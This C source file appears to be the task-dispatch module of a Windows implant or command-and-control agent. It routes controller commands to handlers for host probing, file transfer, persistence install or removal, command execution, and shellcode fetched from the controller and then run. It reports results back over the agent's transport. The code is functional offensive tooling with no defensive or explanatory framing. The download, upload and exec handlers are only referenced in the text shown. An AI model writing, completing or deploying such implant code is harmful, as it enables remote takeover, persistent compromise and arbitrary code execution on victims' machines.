#include "command.h"

#include "persist.h"
#include "probe.h"
#include "protocol.h"
#include "shellcode.h"
#include "config.h"

#include <windows.h>

#include <string.h>

typedef bool (*command_function)(agent_transport *,
                                       const uint8_t *,
                                       const agent_task *,
                                       uint8_t *,
                                       size_t,
                                       uint8_t *,
                                       size_t);

typedef struct command_spec {
    command_id id;
    const char *name;
    command_function execute;
} command_spec;

static const command_spec g_commands[] = {
    {COMMAND_ENVIRONMENT_PROBE, "environment_probe", command_probe},
    {COMMAND_DOWNLOAD, "download", command_download},
    {COMMAND_UPLOAD, "upload", command_upload},
    {COMMAND_SHELLCODE_EXECUTE, "shellcode_execute", command_shellcode},
    {COMMAND_PERSIST, "persist", command_persist},
    {COMMAND_EXEC, "exec", command_exec}
};

static bool parse_one_byte_ack(const uint8_t *frame_data,
                               size_t frame_length,
                               message_kind expected_kind)
{
    wire_frame_view frame;
    wire_reader reader;
    uint8_t status = 0U;
    if (!frame_decode(frame_data, frame_length, &frame) ||
        frame.kind != expected_kind) {
        return false;
    }
    reader_init(&reader, frame.body, frame.body_length);
    return read_u8(&reader, &status) && status == 1U &&
           reader_done(&reader);
}

bool command_send_result(agent_transport *transport,
                               const uint8_t callback_uuid[UUID_SIZE],
                               const agent_task *task,
                               bool success,
                               uint64_t size,
                               const uint8_t digest[SHA256_SIZE],
                               uint32_t error_code,
                               const char *label,
                               uint8_t *frame,
                               size_t frame_capacity,
                               uint8_t *response,
                               size_t response_capacity)
{
    uint8_t body[UUID_SIZE + 2U + 8U + SHA256_SIZE + 4U + 1U +
                 FILENAME_CAPACITY];
    uint8_t zero_digest[SHA256_SIZE] = {0U};
    const uint8_t *selected_digest = (success && digest != NULL) ? digest : zero_digest;
    size_t label_length = label == NULL ? 0U : strlen(label);
    wire_writer writer;
    size_t frame_length = 0U;
    size_t response_length = 0U;
    bool encoded;

    if (transport == NULL || callback_uuid == NULL || task == NULL ||
        frame == NULL || response == NULL || label_length > UINT8_MAX) {
        return false;
    }
    writer_init(&writer, body, sizeof(body));
    encoded = write_bytes(&writer, task->uuid, UUID_SIZE) &&
              write_u8(&writer, (uint8_t)task->command) &&
              write_u8(&writer, success ? (uint8_t)0U : (uint8_t)1U) &&
              write_u64(&writer, size) &&
              write_bytes(&writer, selected_digest, SHA256_SIZE) &&
              write_u32(&writer, error_code) &&
              write_text8(&writer, label, label_length) &&
              frame_encode(COMMAND_RESULT_REQUEST,
                                 body, writer.length, frame, frame_capacity,
                                 &frame_length) &&
              transport_exchange(transport, callback_uuid,
                                       frame, frame_length, response,
                                       response_capacity, &response_length) &&
              parse_one_byte_ack(response, response_length,
                                 COMMAND_RESULT_ACK);
    SecureZeroMemory(zero_digest, sizeof(zero_digest));
    SecureZeroMemory(body, sizeof(body));
    return encoded;
}

static bool build_probe_response(const uint8_t task_uuid[UUID_SIZE],
                                 const probe_result *probe,
                                 uint8_t *frame,
                                 size_t frame_capacity,
                                 size_t *frame_length)
{
    uint8_t result[PROBE_RESULT_SIZE];
    uint8_t body[UUID_SIZE + 1U + PROBE_RESULT_SIZE];
    size_t result_length = 0U;
    wire_writer writer;
    bool success;

    if (!probe_encode(probe, result, sizeof(result), &result_length)) {
        return false;
    }
    writer_init(&writer, body, sizeof(body));
    success = write_bytes(&writer, task_uuid, UUID_SIZE) &&
              write_u8(&writer, 0U) &&
              write_bytes(&writer, result, result_length) &&
              frame_encode(RESPONSE_REQUEST, body, writer.length,
                                 frame, frame_capacity, frame_length);
    SecureZeroMemory(result, sizeof(result));
    SecureZeroMemory(body, sizeof(body));
    return success;
}

bool command_probe(agent_transport *transport,
                         const uint8_t callback_uuid[UUID_SIZE],
                         const agent_task *task,
                         uint8_t *frame,
                         size_t frame_capacity,
                         uint8_t *response,
                         size_t response_capacity)
{
    probe_result probe;
    size_t frame_length = 0U;
    size_t response_length = 0U;
    bool success;

    ZeroMemory(&probe, sizeof(probe));
    probe_collect(&probe);
    success = build_probe_response(task->uuid, &probe, frame, frame_capacity,
                                   &frame_length) &&
              transport_exchange(transport, callback_uuid,
                                       frame, frame_length, response,
                                       response_capacity, &response_length) &&
              parse_one_byte_ack(response, response_length, RESPONSE_ACK);
    SecureZeroMemory(&probe, sizeof(probe));
    return success;
}

bool command_shellcode(agent_transport *transport,
                             const uint8_t callback_uuid[UUID_SIZE],
                             const agent_task *task,
                             uint8_t *frame,
                             size_t frame_capacity,
                             uint8_t *response,
                             size_t response_capacity)
{
    uint8_t digest[SHA256_SIZE] = {0U};
    uint32_t exit_code = 0U;
    uint32_t error_code = 0U;
    bool ran;

    ran = shellcode_fetch_and_run(transport, callback_uuid, task,
                                        frame, frame_capacity, response,
                                        response_capacity, digest,
                                        &exit_code, &error_code);
    bool sent;
    if (!ran) {
        sent = command_send_result(transport, callback_uuid, task, false,
                                         task->expected_size, digest, error_code,
                                         "shellcode", frame, frame_capacity,
                                         response, response_capacity);
        SecureZeroMemory(digest, sizeof(digest));
        return sent;
    }
    sent = command_send_result(transport, callback_uuid, task, true,
                                     task->expected_size, digest, exit_code,
                                     "shellcode", frame, frame_capacity,
                                     response, response_capacity);
    SecureZeroMemory(digest, sizeof(digest));
    return sent;
}

bool command_persist(agent_transport *transport,
                           const uint8_t callback_uuid[UUID_SIZE],
                           const agent_task *task,
                           uint8_t *frame,
                           size_t frame_capacity,
                           uint8_t *response,
                           size_t response_capacity)
{
    uint32_t error_code = 0U;
    const char *label = task->persist_action == PERSIST_INSTALL ?
                        "install" : "remove";
    bool success = persist_apply(task->persist_action, &error_code);
    bool sent = command_send_result(transport, callback_uuid, task, success,
                                          0U, NULL, error_code, label, frame,
                                          frame_capacity, response,
                                          response_capacity);
    return sent;
}

bool command_dispatch(agent_transport *transport,
                            const uint8_t callback_uuid[UUID_SIZE],
                            const agent_task *task,
                            uint8_t *frame,
                            size_t frame_capacity,
                            uint8_t *response,
                            size_t response_capacity)
{
    size_t index;
    if (transport == NULL || callback_uuid == NULL || task == NULL ||
        !task->present) {
        return false;
    }
    for (index = 0U; index < sizeof(g_commands) / sizeof(g_commands[0]); ++index) {
        if (g_commands[index].id == task->command) {
            return g_commands[index].execute(transport, callback_uuid, task,
                                             frame, frame_capacity, response,
                                             response_capacity);
        }
    }
    return false;
}